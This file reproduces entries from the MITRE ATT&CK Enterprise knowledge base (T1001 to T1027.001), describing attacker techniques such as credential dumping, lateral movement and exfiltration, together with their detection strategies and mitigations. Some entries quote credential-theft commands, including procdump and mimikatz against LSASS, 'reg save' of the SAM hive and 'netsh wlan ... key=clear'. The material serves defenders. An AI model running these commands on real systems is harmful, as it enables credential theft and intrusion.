# MITRE ATT&CK Enterprise v20.1
# ATT&CK(R) is (c) The MITRE Corporation (attack.mitre.org), used under the ATT&CK Terms of Use.

### T1001 Data Obfuscation
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may obfuscate command and control traffic to make it more difficult to detect. Command and control (C2) communications are hidden (but not necessarily encrypted) in an attempt to make the content more difficult to discover or decipher and to make the communication less conspicuous and hide commands from being seen. This encompasses many methods, such as adding junk data to protocol traffic, using steganography, or impersonating legitimate protocols.
Detection: Detect Obfuscated C2 via Network Traffic Analysis - Detects excessive outbound traffic to remote host over HTTP(S) from uncommon or previously unseen processes.
Mitigations: Network Intrusion Prevention
Used by: Gamaredon Group

### T1001.001 Junk Data
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may add junk data to protocols used for command and control to make detection more difficult. By adding random or meaningless data to the protocols used for command and control, adversaries can prevent trivial methods for decoding, deciphering, or otherwise analyzing the traffic. Examples may include appending/prepending data with junk characters or writing junk characters between significant characters.
Detection: Detecting Junk Data in C2 Channels via Behavioral Analysis - Processes generating large outbound connections with disproportionate send/receive ratios, often to uncommon ports or hosts, potentially inserting meaningless data into protocol payloads.
Mitigations: Network Intrusion Prevention
Used by: APT28

### T1001.002 Steganography
Tactics: command-and-control. Platforms: Linux, macOS, Windows, ESXi.
Adversaries may use steganographic techniques to hide command and control traffic to make detection efforts more difficult. Steganographic techniques can be used to hide data in digital messages that are transferred between systems. This hidden information can be used for command and control of compromised systems. In some cases, the passing of files embedded using steganography, such as image or document files, can be used for command and control.
Detection: Detecting Steganographic Command and Control via File + Network Correlation - Detect the creation or modification of common media file formats (e.g., .jpg, .png, .wav) following suspicious process activity like compression or encryption, especially when paired with lateral movement or exfiltration behavior.
Mitigations: Network Intrusion Prevention
Used by: Axiom

### T1001.003 Protocol or Service Impersonation
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may impersonate legitimate protocols or web service traffic to disguise command and control activity and thwart analysis efforts. By impersonating legitimate protocols or web services, adversaries can make their command and control traffic blend in with legitimate network traffic. Adversaries may impersonate a fake SSL/TLS handshake to make it look like subsequent traffic is SSL/TLS encrypted, potentially interfering with some security tooling, or to make the traffic look like it is related with a trusted entity. Adversaries may also leverage legitimate protocols to impersonate expected web traffic or trusted services. For example, adversaries may manipulate HTTP headers, URI end
Detection: Detecting Protocol or Service Impersonation via Anomalous TLS, HTTP Header, and Port Mismatch Correlation - Untrusted processes creating outbound TLS/HTTPS connections with malformed certificates or header fields, often mismatched with target service behavior. Detects protocol impersonation attempts via traffic metadata analysis and host process 
Mitigations: Network Intrusion Prevention
Used by: Higaisa, Lazarus Group, Mustang Panda

### T1003 OS Credential Dumping
Tactics: credential-access. Platforms: Linux, macOS, Windows.
Adversaries may attempt to dump credentials to obtain account login and credential material, normally in the form of a hash or a clear text password. Credentials can be obtained from OS caches, memory, or structures. Credentials can then be used to perform Lateral Movement and access restricted information. Several of the tools mentioned in associated sub-techniques may be used by both adversaries and professional security testers. Additional custom tools likely exist as well.
Detection: Credential Dumping via Sensitive Memory and Registry Access Correlation - Processes accessing LSASS memory or SAM registry hives outside of trusted security tools, often followed by file creation or lateral movement. Detects unauthorized access to sensitive OS subsystems for credential extraction.
Mitigations: Encrypt Sensitive Information; Behavior Prevention on Endpoint; Password Policies; User Training; Privileged Account Management
Used by: APT28, APT32, APT39, Axiom, BlackByte, Ember Bear

### T1003.001 LSASS Memory
Tactics: credential-access. Platforms: Windows.
Adversaries may attempt to access credential material stored in the process memory of the Local Security Authority Subsystem Service (LSASS). After a user logs on, the system generates and stores a variety of credential materials in LSASS process memory. These credential materials can be harvested by an administrative user or SYSTEM and used to conduct Lateral Movement using Use Alternate Authentication Material. As well as in-memory techniques, the LSASS process memory can be dumped from the target host and analyzed on a local system. For example, on the target host use procdump: * `procdump -ma lsass.exe lsass_dump` Locally, mimikatz can be run using: * `sekurlsa::Minidump lsassdump.dmp` *
Detection: Detection of Credential Dumping from LSASS Memory via Access and Dump Sequence - A non-privileged or abnormal process attempts to open a handle with full access (0x1F0FFF) to lsass.exe and subsequently invokes memory dump, file creation, or registry modification indicative of credential scraping. This behavior chain ref
Mitigations: Operating System Configuration; Credential Access Protection; Privileged Process Integrity; Privileged Account Management; User Training
Used by: APT1, APT28, APT3, APT32, APT33, APT39

### T1003.002 Security Account Manager
Tactics: credential-access. Platforms: Windows.
Adversaries may attempt to extract credential material from the Security Account Manager (SAM) database either through in-memory techniques or through the Windows Registry where the SAM database is stored. The SAM is a database file that contains local accounts for the host, typically those found with the `net user` command. Enumerating the SAM database requires SYSTEM level access. A number of tools can be used to retrieve the SAM file through in-memory techniques: * pwdumpx.exe * gsecdump * Mimikatz * secretsdump.py Alternatively, the SAM can be extracted from the Registry with Reg: * `reg save HKLM\sam sam` * `reg save HKLM\system system` Creddump7 can then be used to process the SAM data
Detection: Credential Dumping from SAM via Registry Dump and Local File Access - An adversary running with SYSTEM-level privileges executes commands or accesses registry keys to dump the SAM hive or directly reads sensitive local files from the config directory. This behavior often involves sequential access to HKLM\SAM
Mitigations: Password Policies; Privileged Account Management; Operating System Configuration; User Training
Used by: APT29, APT41, APT5, Agrius, Daggerfly, Dragonfly

### T1003.003 NTDS
Tactics: credential-access. Platforms: Windows.
Adversaries may attempt to access or create a copy of the Active Directory domain database in order to steal credential information, as well as obtain other information about domain members such as devices, users, and access rights. By default, the NTDS file (NTDS.dit) is located in `%SystemRoot%\NTDS\Ntds.dit` of a domain controller. In addition to looking for NTDS files on active Domain Controllers, adversaries may search for backups that contain the same or similar information. The following tools and techniques can be used to enumerate the NTDS file and the contents of the entire Active Directory hashes. * Volume Shadow Copy * secretsdump.py * Using the in-built Windows tool, ntdsutil.ex
Detection: Detection of NTDS.dit Credential Dumping from Domain Controllers - Detects credential dumping attempts targeting the NTDS.dit database by monitoring shadow copy creation, suspicious file access to %SystemRoot%\NTDS\ntds.dit, and the use of tooling like ntdsutil.exe or volume management APIs.
Mitigations: Password Policies; Privileged Account Management; User Training; Encrypt Sensitive Information
Used by: APT28, APT41, Chimera, Dragonfly, FIN13, FIN6

### T1003.004 LSA Secrets
Tactics: credential-access. Platforms: Windows.
Adversaries with SYSTEM access to a host may attempt to access Local Security Authority (LSA) secrets, which can contain a variety of different credential materials, such as credentials for service accounts. LSA secrets are stored in the registry at `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets`. LSA secrets can also be dumped from memory. Reg can be used to extract from the Registry. Mimikatz can be used to extract secrets from memory.
Detection: Detection of LSA Secrets Dumping via Registry and Memory Extraction - Detects adversary activity aimed at accessing LSA Secrets, including registry key export of HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets or memory scraping via tools such as Mimikatz or PowerSploit's Invoke-Mimikatz.
Mitigations: Password Policies; Privileged Account Management; User Training
Used by: APT29, APT33, Dragonfly, Ember Bear, Ke3chang, Leafminer

### T1003.005 Cached Domain Credentials
Tactics: credential-access. Platforms: Windows, Linux.
Adversaries may attempt to access cached domain credentials used to allow authentication to occur in the event a domain controller is unavailable. On Windows Vista and newer, the hash format is DCC2 (Domain Cached Credentials version 2) hash, also known as MS-Cache v2 hash. The number of default cached credentials varies and can be altered per system. This hash does not allow pass-the-hash style attacks, and instead requires Password Cracking to recover the plaintext password. On Linux systems, Active Directory credentials can be accessed through caches maintained by software like System Security Services Daemon (SSSD) or Quest Authentication Services (formerly VAS). Cached credential hashes
Detection: Detection of Cached Domain Credential Dumping via Local Hash Cache Access - Detects adversary behavior accessing Windows cached domain credential files using tools like Mimikatz, reg.exe, or PowerShell, often combined with registry exports or LSASS memory scraping.
Mitigations: Active Directory Configuration; User Training; Password Policies; Operating System Configuration; Privileged Account Management
Used by: APT33, Leafminer, MuddyWater, OilRig

### T1003.006 DCSync
Tactics: credential-access. Platforms: Windows.
Adversaries may attempt to access credentials and other sensitive information by abusing a Windows Domain Controller's application programming interface (API) to simulate the replication process from a remote domain controller using a technique called DCSync. Members of the Administrators, Domain Admins, and Enterprise Admin groups or computer accounts on the domain controller are able to run DCSync to pull password data from Active Directory, which may include current and historical hashes of potentially useful accounts such as KRBTGT and Administrators. The hashes can then in turn be used to create a Golden Ticket for use in Pass the Ticket or change an account's password as noted in Accou
Detection: Detection of Unauthorized DCSync Operations via Replication API Abuse - Detects unauthorized invocation of replication operations (DCSync) via Directory Replication Service (DRS), often executed by threat actors using Mimikatz or similar tools from non-DC endpoints.
Mitigations: Password Policies; Active Directory Configuration; Privileged Account Management
Used by: Earth Lusca, LAPSUS$, Mustang Panda, NIMBUS MANTICORE, Storm-0501

### T1003.007 Proc Filesystem
Tactics: credential-access. Platforms: Linux.
Adversaries may gather credentials from the proc filesystem or `/proc`. The proc filesystem is a pseudo-filesystem used as an interface to kernel data structures for Linux based systems managing virtual memory. For each process, the `/proc/<PID>/maps` file shows how memory is mapped within the process’s virtual address space. And `/proc/<PID>/mem`, exposed for debugging purposes, provides access to the process’s virtual address space. When executing with root privileges, adversaries can search these memory locations for all processes on a system that contain patterns indicative of credentials. Adversaries may use regex patterns, such as `grep -E "^[0-9a-f-]* r" /proc/"$pid"/maps | cut -d' ' 
Detection: Detecting OS Credential Dumping via /proc Filesystem Access on Linux - Monitoring adversary access to sensitive process memory via the /proc filesystem to extract credential material, often involving multi-step access to /proc/[pid]/mem or /proc/[pid]/maps combined with privilege escalation or credential scrap
Mitigations: Password Policies; Privileged Account Management

### T1003.008 /etc/passwd and /etc/shadow
Tactics: credential-access. Platforms: Linux.
Adversaries may attempt to dump the contents of `/etc/passwd` and `/etc/shadow` to enable offline password cracking. Most modern Linux operating systems use a combination of `/etc/passwd` and `/etc/shadow` to store user account information, including password hashes in `/etc/shadow`. By default, `/etc/shadow` is only readable by the root user. Linux stores user information such as user ID, group ID, home directory path, and login shell in `/etc/passwd`. A "user" on the system may belong to a person or a service. All password hashes are stored in `/etc/shadow` - including entries for users with no passwords and users with locked or disabled accounts. Adversaries may attempt to read or dump th
Detection: Credential Access via /etc/passwd and /etc/shadow Parsing - Adversaries attempt to read sensitive files such as /etc/passwd and /etc/shadow for credential dumping. This may involve access to the files directly via command-line utilities (e.g., cat, less), creation of backup copies, or parsing throug
Mitigations: Privileged Account Management; Password Policies

### T1005 Data from Local System
Tactics: collection. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may search local system sources, such as file systems, configuration files, local databases, virtual machine files, or process memory, to find files of interest and sensitive data prior to Exfiltration. Adversaries may do this using a Command and Scripting Interpreter, such as cmd as well as a Network Device CLI, which have functionality to interact with the file system to gather information. Adversaries may also use Automated Collection on the local system.
Detection: Detection of Local Data Collection Prior to Exfiltration - Adversaries collecting local files via PowerShell, WMI, or direct file API calls often include recursive file listings, targeted file reads, and temporary file staging.
Mitigations: Data Loss Prevention
Used by: APT1, APT28, APT29, APT3, APT37, APT38

### T1006 Direct Volume Access
Tactics: stealth. Platforms: Network Devices, Windows.
Adversaries may directly access a volume to bypass file access controls and file system monitoring. Windows allows programs to have direct access to logical volumes. Programs with direct access may read and write files directly from the drive by analyzing file system data structures. This technique may bypass Windows file access controls as well as file system monitoring tools. Utilities, such as `NinjaCopy`, exist to perform these actions in PowerShell. Adversaries may also use built-in or third-party utilities (such as `vssadmin`, `wbadmin`, and esentutl) to create shadow copies or backups of data from system volumes.
Detection: Detection of Direct Volume Access for File System Evasion - Processes accessing raw logical drives (e.g., \.\C:) to bypass file system protections or directly manipulate data structures.
Mitigations: Behavior Prevention on Endpoint; User Account Management
Used by: Scattered Spider, Volt Typhoon

### T1007 System Service Discovery
Tactics: discovery. Platforms: Linux, macOS, Windows.
Adversaries may try to gather information about registered local system services. Adversaries may obtain information about services using tools as well as OS utility commands such as `sc query`, `tasklist /svc`, `systemctl --type=service`, and `net start`. Adversaries may also gather information about schedule tasks via commands such as `schtasks` on Windows or `crontab -l` on Linux and macOS. Adversaries may use the information from System Service Discovery during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions.
Detection: Detection of System Service Discovery Commands Across OS Platforms - Enumeration of services via native CLI tools (e.g., `sc query`, `tasklist /svc`, `net start`) or API calls via PowerShell and WMI.
Used by: APT1, Aquatic Panda, BRONZE BUTLER, Chimera, Earth Lusca, Indrik Spider

### T1008 Fallback Channels
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may use fallback or alternate communication channels if the primary channel is compromised or inaccessible in order to maintain reliable command and control and to avoid data transfer thresholds.
Detection: Behavioral Detection of Fallback or Alternate C2 Channels - Establishing network connections on uncommon ports or protocols following C2 disruption or blocking. Often executed by processes that typically exhibit no network activity.
Mitigations: Network Intrusion Prevention
Used by: APT41, FIN7, Lazarus Group, OilRig, UNC3886

### T1010 Application Window Discovery
Tactics: discovery. Platforms: Linux, macOS, Windows.
Adversaries may attempt to get a listing of open application windows. Window listings could convey information about how the system is used. For example, information about application windows could be used to identify potential data to collect as well as identifying security tooling (Security Software Discovery) to evade. Adversaries typically abuse system features for this type of enumeration. For example, they may gather information through native system features such as Command and Scripting Interpreter commands and Native API functions.
Detection: Detection of Application Window Enumeration via API or Scripting - Processes using Win32 API calls (e.g., EnumWindows, GetForegroundWindow) or scripting tools (e.g., PowerShell, VBScript) to enumerate open windows. These often appear with reconnaissance or data collection TTPs.
Used by: HEXANE, Lazarus Group, Volt Typhoon

### T1011 Exfiltration Over Other Network Medium
Tactics: exfiltration. Platforms: Linux, macOS, Windows.
Adversaries may attempt to exfiltrate data over a different network medium than the command and control channel. If the command and control network is a wired Internet connection, the exfiltration may occur, for example, over a WiFi connection, modem, cellular data connection, Bluetooth, or another radio frequency (RF) channel. Adversaries may choose to do this if they have sufficient access or proximity, and the connection might not be secured or defended as well as the primary Internet-connected channel because it is not routed through the same enterprise network.
Detection: Detection of Exfiltration Over Alternate Network Interfaces - Execution of file transfer or network access activity through non-primary interfaces (e.g., WiFi, Bluetooth, cellular) by processes not typically associated with such behavior (e.g., rundll32, powershell, regsvr32).
Mitigations: Disable or Remove Feature or Program; Operating System Configuration

### T1011.001 Exfiltration Over Bluetooth
Tactics: exfiltration. Platforms: Linux, macOS, Windows.
Adversaries may attempt to exfiltrate data over Bluetooth rather than the command and control channel. If the command and control network is a wired Internet connection, an adversary may opt to exfiltrate data using a Bluetooth communication channel. Adversaries may choose to do this if they have sufficient access and proximity. Bluetooth connections might not be secured or defended as well as the primary Internet-connected channel because it is not routed through the same enterprise network.
Detection: Detection of Bluetooth-Based Data Exfiltration - Detection of non-interactive or suspicious processes accessing Bluetooth interfaces and transmitting outbound traffic following file access or staging activity.
Mitigations: Disable or Remove Feature or Program; Operating System Configuration

### T1012 Query Registry
Tactics: discovery. Platforms: Windows.
Adversaries may interact with the Windows Registry to gather information about the system, configuration, and installed software. The Registry contains a significant amount of information about the operating system, configuration, software, and security. Information can easily be queried using the Reg utility, though other means to access the Registry exist. Some of the information may help adversaries to further their operation within a network. Adversaries may use the information from Query Registry during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions.
Detection: Detection of Registry Query for Environmental Discovery - Registry read access associated with suspicious or non-interactive processes querying system config, installed software, or security settings.
Used by: APT32, APT38, APT39, APT41, BlackByte, Chimera

### T1014 Rootkit
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may use rootkits to hide the presence of programs, files, network connections, services, drivers, and other system components. Rootkits are programs that hide the existence of malware by intercepting/hooking and modifying operating system API calls that supply system information. Rootkits or rootkit enabling functionality may reside at the user or kernel level in the operating system or lower, to include a hypervisor or System Firmware. Rootkits have been seen for Windows, Linux, and Mac OS X systems. Rootkits that reside or modify boot sectors are known as Bootkits and specifically target the boot process of the operating system.
Detection: Detection of Kernel/User-Level Rootkit Behavior Across Platforms - Unauthorized or anomalous loading of kernel-mode drivers or DLLs, concealed services, or abnormal modification of boot components indicative of rootkit activity.
Used by: APT28, APT41, Rocke, TeamTNT, UNC3886, Winnti Group

### T1016 System Network Configuration Discovery
Tactics: discovery. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may look for details about the network configuration and settings, such as IP and/or MAC addresses, of systems they access or through information discovery of remote systems. Several operating system administration utilities exist that can be used to gather this information. Examples include Arp, ipconfig/ifconfig, nbtstat, and route. Adversaries may also leverage a Network Device CLI on network devices to gather information about configurations and settings, such as IP addresses of configured interfaces and static/dynamic routes (e.g. `show ip route`, `show ip interface`). On ESXi, adversaries may leverage esxcli to gather network configuration information. For example, the comm
Detection: Behavioral Detection of System Network Configuration Discovery - Execution of built-in tools (e.g., ipconfig, route, netsh) or PowerShell/WMI queries to enumerate IP, MAC, interface status, or routing configuration.
Used by: APT1, APT19, APT3, APT32, APT41, APT42

### T1016.001 Internet Connection Discovery
Tactics: discovery. Platforms: Windows, Linux, macOS, ESXi.
Adversaries may check for Internet connectivity on compromised systems. This may be performed during automated discovery and can be accomplished in numerous ways such as using Ping, `tracert`, and GET requests to websites, or performing initial speed testing to confirm bandwidth. Adversaries may use the results and responses from these requests to determine if the system is capable of communicating with their C2 servers before attempting to connect to them. The results may also be used to identify routes, redirectors, and proxy servers.
Detection: Behavioral Detection of Internet Connection Discovery - Execution of utilities (e.g., ping, tracert, Test-NetConnection) or scripted methods to test Internet connectivity by interacting with external IPs/domains.
Used by: APT29, FIN13, FIN8, Gamaredon Group, HAFNIUM, HEXANE

### T1016.002 Wi-Fi Discovery
Tactics: discovery. Platforms: Linux, Windows, macOS.
Adversaries may search for information about Wi-Fi networks, such as network names and passwords, on compromised systems. Adversaries may use Wi-Fi information as part of Account Discovery, Remote System Discovery, and other discovery or Credential Access activity to support both ongoing and future campaigns. Adversaries may collect various types of information about Wi-Fi networks from hosts. For example, on Windows names and passwords of all Wi-Fi networks a device has previously connected to may be available through `netsh wlan show profiles` to enumerate Wi-Fi names and then `netsh wlan show profile “Wi-Fi name” key=clear` to show a Wi-Fi network’s corresponding password. Additionally, n
Detection: Behavioral Detection of Wi-Fi Discovery Activity - Enumeration of saved Wi-Fi profiles and cleartext password retrieval using `netsh wlan` or API-level access to `wlanAPI.dll`.
Used by: Magic Hound

### T1018 Remote System Discovery
Tactics: discovery. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may attempt to get a listing of other systems by IP address, hostname, or other logical identifier on a network that may be used for Lateral Movement from the current system. Functionality could exist within remote access tools to enable this, but utilities available on the operating system could also be used such as Ping, `net view` using Net, or, on ESXi servers, `esxcli network diag ping`. Adversaries may also analyze data from local host files (ex: `C:\Windows\System32\Drivers\etc\hosts` or `/etc/hosts`) or other passive means (such as local Arp cache entries) in order to discover the presence of remote systems in an environment. Adversaries may also target discovery of netwo
Detection: Detection Strategy for Remote System Enumeration Behavior - Execution of network enumeration utilities (e.g., net.exe, ping.exe, tracert.exe) in short succession, often chained with lateral movement tools or system enumeration commands.
Used by: APT3, APT32, APT39, APT41, Agrius, Akira

### T1020 Automated Exfiltration
Tactics: exfiltration. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may exfiltrate data, such as sensitive documents, through the use of automated processing after being gathered during Collection. When automated exfiltration is used, other exfiltration techniques likely apply as well to transfer the information out of the network, such as Exfiltration Over C2 Channel and Exfiltration Over Alternative Protocol.
Detection: Automated Exfiltration Detection Strategy - Detection of automated tools or scripts periodically transmitting data to external destinations using scheduled tasks or background processes.
Used by: Gamaredon Group, Ke3chang, Kimsuky, RedCurl, Sidewinder, Tropic Trooper

### T1020.001 Traffic Duplication
Tactics: exfiltration. Platforms: Network Devices, IaaS.
Adversaries may leverage traffic mirroring in order to automate data exfiltration over compromised infrastructure. Traffic mirroring is a native feature for some devices, often used for network analysis. For example, devices may be configured to forward network traffic to one or more destinations for analysis by a network analyzer or other monitoring device. Adversaries may abuse traffic mirroring to mirror or redirect network traffic through other infrastructure they control. Malicious modifications to network devices to enable traffic redirection may be possible through ROMMONkit or Patch System Image. Many cloud-based environments also support traffic mirroring. For example, AWS Traffic M
Detection: Detection Strategy for Traffic Duplication via Mirroring in IaaS and Network Devices - Configuration changes to virtual TAP/mirror policies that forward traffic to unapproved destinations. Detection correlates management plane API calls with mirrored traffic observation.
Mitigations: Encrypt Sensitive Information; User Account Management; Data Loss Prevention
Used by: Salt Typhoon

### T1021 Remote Services
Tactics: lateral-movement. Platforms: Linux, macOS, Windows, IaaS, ESXi.
Adversaries may use Valid Accounts to log into a service that accepts remote connections, such as telnet, SSH, and VNC. The adversary may then perform actions as the logged-on user. In an enterprise environment, servers and workstations can be organized into domains. Domains provide centralized identity management, allowing users to log in using one set of credentials across the entire network. If an adversary is able to obtain a set of valid domain credentials, they could log in to many different machines using remote access protocols such as secure shell (SSH) or remote desktop protocol (RDP). They could also log in to accessible SaaS or IaaS services, such as those that federate their ide
Detection: Behavioral Detection Strategy for Remote Service Logins and Post-Access Activity - Logon via RDP or WMI by a user account followed by uncommon command execution, file manipulation, or lateral network connections.
Mitigations: Limit Access to Resource Over Network; Audit; User Account Management; Disable or Remove Feature or Program; Multi-factor Authentication
Used by: Aquatic Panda, Ember Bear, Wizard Spider

### T1021.001 Remote Desktop Protocol
Tactics: lateral-movement. Platforms: Windows.
Adversaries may use Valid Accounts to log into a computer using the Remote Desktop Protocol (RDP). The adversary may then perform actions as the logged-on user. Remote desktop is a common feature in operating systems. It allows a user to log into an interactive session with a system desktop graphical user interface on a remote system. Microsoft refers to its implementation of the Remote Desktop Protocol (RDP) as Remote Desktop Services (RDS). Adversaries may connect to a remote system over RDP/RDS to expand access if the service is enabled and allows access to accounts with known credentials. Adversaries will likely use Credential Access techniques to acquire credentials to use with RDP. Adv
Detection: Multi-event Detection Strategy for RDP-Based Remote Logins and Post-Access Activity - Remote Desktop (RDP) logon by a user followed by unusual process execution, file access, or lateral movement activity within a short timeframe.
Mitigations: Audit; Limit Access to Resource Over Network; Network Segmentation; Operating System Configuration; Disable or Remove Feature or Program
Used by: APT1, APT3, APT39, APT41, APT5, Agrius

### T1021.002 SMB/Windows Admin Shares
Tactics: lateral-movement. Platforms: Windows.
Adversaries may use Valid Accounts to interact with a remote network share using Server Message Block (SMB). The adversary may then perform actions as the logged-on user. SMB is a file, printer, and serial port sharing protocol for Windows machines on the same network or domain. Adversaries may use SMB to interact with file shares, allowing them to move laterally throughout a network. Linux and macOS implementations of SMB typically use Samba. Windows systems have hidden network shares that are accessible only to administrators and provide the ability for remote file copy and other administrative functions. Example network shares include `C$`, `ADMIN$`, and `IPC$`. Adversaries may use this t
Detection: Multi-Event Detection for SMB Admin Share Lateral Movement - An SMB-based remote file share access followed by lateral movement actions such as remote service creation, task scheduling, or suspicious process execution on the target host using ADMIN$ or C$ shares.
Mitigations: Privileged Account Management; Limit Access to Resource Over Network; Filter Network Traffic; Password Policies
Used by: APT28, APT3, APT32, APT39, APT41, Aquatic Panda

### T1021.003 Distributed Component Object Model
Tactics: lateral-movement. Platforms: Windows.
Adversaries may use Valid Accounts to interact with remote machines by taking advantage of Distributed Component Object Model (DCOM). The adversary may then perform actions as the logged-on user. The Windows Component Object Model (COM) is a component of the native Windows application programming interface (API) that enables interaction between software objects, or executable code that implements one or more interfaces. Through COM, a client object can call methods of server objects, which are typically Dynamic Link Libraries (DLL) or executables (EXE). Distributed COM (DCOM) is transparent middleware that extends the functionality of COM beyond a local computer using remote procedure call (
Detection: Multi-Event Behavioral Detection for DCOM-Based Remote Code Execution - A remote DCOM invocation by a privileged account using RPC (port 135), followed by abnormal process instantiation or module loading on the remote system indicative of code execution.
Mitigations: Disable or Remove Feature or Program; Application Isolation and Sandboxing; Network Segmentation; Privileged Account Management

### T1021.004 SSH
Tactics: lateral-movement. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may use Valid Accounts to log into remote machines using Secure Shell (SSH). The adversary may then perform actions as the logged-on user. SSH is a protocol that allows authorized users to open remote shells on other computers. Many Linux and macOS versions come with SSH installed by default, although typically disabled until the user enables it. On ESXi, SSH can be enabled either directly on the host (e.g., via `vim-cmd hostsvc/enable_ssh`) or via vCenter. Modern versions of Windows include a built-in SSH server and client. The SSH server can be configured to use standard password authentication or public-private keypairs in lieu of or in addition to a password. In this authenti
Detection: Behavioral Detection of Remote SSH Logins Followed by Post-Login Execution - SSH login from a remote system (via sshd), followed by user context execution of suspicious binaries or privilege escalation behavior.
Mitigations: Disable or Remove Feature or Program; Multi-factor Authentication; User Account Management
Used by: APT39, APT5, Aquatic Panda, BlackTech, FIN13, FIN7

### T1021.005 VNC
Tactics: lateral-movement. Platforms: Linux, Windows, macOS.
Adversaries may use Valid Accounts to remotely control machines using Virtual Network Computing (VNC). VNC is a platform-independent desktop sharing system that uses the RFB (“remote framebuffer”) protocol to enable users to remotely control another computer’s display by relaying the screen, mouse, and keyboard inputs over the network. VNC differs from Remote Desktop Protocol as VNC is screen-sharing software rather than resource-sharing software. By default, VNC uses the system's authentication, but it can be configured to use credentials specific to VNC. Adversaries may abuse VNC to perform malicious actions as the logged-on user such as opening documents, downloading files, and running ar
Detection: Behavioral Detection of Unauthorized VNC Remote Control Sessions - Detection of VNC service or executable starting unexpectedly, followed by user session creation and interactive desktop activity (mouse/keyboard simulation).
Mitigations: Disable or Remove Feature or Program; Filter Network Traffic; Audit; Limit Software Installation
Used by: FIN7, Fox Kitten, GCMAN, Gamaredon Group

### T1021.006 Windows Remote Management
Tactics: lateral-movement. Platforms: Windows.
Adversaries may use Valid Accounts to interact with remote systems using Windows Remote Management (WinRM). The adversary may then perform actions as the logged-on user. WinRM is the name of both a Windows service and a protocol that allows a user to interact with a remote system (e.g., run an executable, modify the Registry, modify services). It may be called with the `winrm` command or by any number of programs such as PowerShell. WinRM can be used as a method of remotely interacting with Windows Management Instrumentation.
Detection: Behavioral Detection of WinRM-Based Remote Access - Adversaries using WinRM to remotely execute commands, launch child processes, or access WMI. The detection chain includes service use, network activity, remote session logon, and process creation within a short temporal window.
Mitigations: Disable or Remove Feature or Program; Privileged Account Management; Network Segmentation
Used by: Chimera, FIN13, Storm-0501, Threat Group-3390, Wizard Spider

### T1021.007 Cloud Services
Tactics: lateral-movement. Platforms: IaaS, Identity Provider, Office Suite, SaaS.
Adversaries may log into accessible cloud services within a compromised environment using Valid Accounts that are synchronized with or federated to on-premises user identities. The adversary may then perform management actions or access cloud-hosted resources as the logged-on user. Many enterprises federate centrally managed user identities to cloud services, allowing users to log in with their domain credentials in order to access the cloud control plane. Similarly, adversaries may connect to available cloud services through the web console or through the cloud command line interface (CLI) (e.g., Cloud API), using commands such as `Connect-AZAccount` for Azure PowerShell, `Connect-MgGraph` 
Detection: Behavioral Detection of Remote Cloud Logins via Valid Accounts - Cloud login from atypical geolocation or user-agent string, followed by resource enumeration or infrastructure manipulation using cloud CLI/API
Mitigations: Multi-factor Authentication; Privileged Account Management
Used by: APT29, Scattered Spider, Storm-0501

### T1021.008 Direct Cloud VM Connections
Tactics: lateral-movement. Platforms: IaaS.
Adversaries may leverage Valid Accounts to log directly into accessible cloud hosted compute infrastructure through cloud native methods. Many cloud providers offer interactive connections to virtual infrastructure that can be accessed through the Cloud API, such as Azure Serial Console, AWS EC2 Instance Connect, and AWS System Manager.. Methods of authentication for these connections can include passwords, application access tokens, or SSH keys. These cloud native methods may, by default, allow for privileged access on the host with SYSTEM or root level access. Adversaries may utilize these cloud native methods to directly access virtual infrastructure and pivot through an environment. Thes
Detection: Detection of Direct VM Console Access via Cloud-Native Methods - Direct login to cloud-hosted virtual machines via cloud-native access methods (e.g., EC2 Instance Connect, Azure Serial Console, SSM), followed by command execution or privilege escalation on the VM
Mitigations: User Account Management; Disable or Remove Feature or Program

### T1025 Data from Removable Media
Tactics: collection. Platforms: Linux, macOS, Windows.
Adversaries may search connected removable media on computers they have compromised to find files of interest. Sensitive data can be collected from any removable media (optical disk drive, USB memory, etc.) connected to the compromised system prior to Exfiltration. Interactive command shells may be in use, and common functionality within cmd may be used to gather information. Some adversaries may also use Automated Collection on removable media.
Detection: Detection of Data Access and Collection from Removable Media - Adversary mounts a USB device and begins enumerating, copying, or compressing files using scripting engines, cmd, or remote access tools.
Mitigations: Data Loss Prevention
Used by: APT28, Gamaredon Group, OilRig, Turla

### T1027 Obfuscated Files or Information
Tactics: stealth. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may attempt to make an executable or file difficult to discover or analyze by encrypting, encoding, or otherwise obfuscating its contents on the system or in transit. This is common behavior that can be used across different platforms and the network to evade defenses. Payloads may be compressed, archived, or encrypted in order to avoid detection. These payloads may be used during Initial Access or later to mitigate detection. Sometimes a user's action may be required to open and Deobfuscate/Decode Files or Information for User Execution. The user may also be required to input a password to open a password protected compressed/encrypted file that was provided by the adversary. Ad
Detection: Behavioral Detection of Obfuscated Files or Information - Correlates script execution or suspicious parent processes with creation or modification of encoded, compressed, or encrypted file formats (e.g., .zip, .7z, .enc) and abnormal command-line syntax or PowerShell obfuscation.
Mitigations: Audit; Behavior Prevention on Endpoint; User Training; Antivirus/Antimalware
Used by: APT-C-36, APT3, APT37, APT41, BackdoorDiplomacy, BlackOasis

### T1027.001 Binary Padding
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may use binary padding to add junk data and change the on-disk representation of malware. This can be done without affecting the functionality or behavior of a binary, but can increase the size of the binary beyond what some security tools are capable of handling due to file size limitations. Binary padding effectively changes the checksum of the file and can also be used to avoid hash-based blocklists and static anti-virus signatures. The padding used is commonly generated by a function to create junk data and then appended to the end or applied to sections of malware. Increasing the file size may decrease the effectiveness of certain tools and detection capabilities that are no
Detection: Detection Strategy for Obfuscated Files or Information: Binary Padding - Detects the creation or execution of padded binary files (e.g., large size but minimal legitimate content) followed by process execution or lateral movement from the host.
